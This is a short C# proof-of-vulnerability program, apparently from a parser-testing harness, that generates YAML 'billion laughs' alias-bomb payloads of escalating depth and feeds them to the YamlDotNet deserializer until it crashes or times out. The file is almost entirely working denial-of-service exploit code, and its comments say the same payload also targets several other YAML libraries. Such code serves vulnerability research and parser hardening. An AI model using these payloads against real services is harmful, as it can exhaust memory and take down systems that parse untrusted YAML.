// PoV — YamlDotNet, alias bomb (the "billion laughs" shape). Uses the shared NuGet harness
// (ttt/nuget/Ttt.PovRunner): generate g(n), consume, one line per level until the consumer dies or the
// watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
using System.Text;
using Ttt.PovRunner;
using YamlDotNet.Serialization;

// n anchors, each a two-element sequence of aliases to the previous one, and a root alias to the
// last — so the *document* is linear in n but the materialised object graph is 2^(n-1) nodes. This
// is the Topology instance proper: the sharing comes from the anchor table, not from the nesting.
// Same payload family as the js-yaml / snakeyaml / PyYAML / go-yaml instances of this name.
static byte[] Generate(int level)
{
    var n = Math.Max(2, level);
    var lines = new List<string> { "a0: &a0 [x]" };
    for (var i = 1; i < n; i++) lines.Add($"a{i}: &a{i} [*a{i - 1},*a{i - 1}]");
    lines.Add($"root: *a{n - 1}");
    return Encoding.UTF8.GetBytes(string.Join("\n", lines) + "\n");
}

static void Consume(byte[] data)
{
    var deserializer = new DeserializerBuilder().Build();
    deserializer.Deserialize<object>(Encoding.UTF8.GetString(data));
}

return BoundedRunner.Run(args, Generate, Consume, "alias-bomb-{0}.yaml");
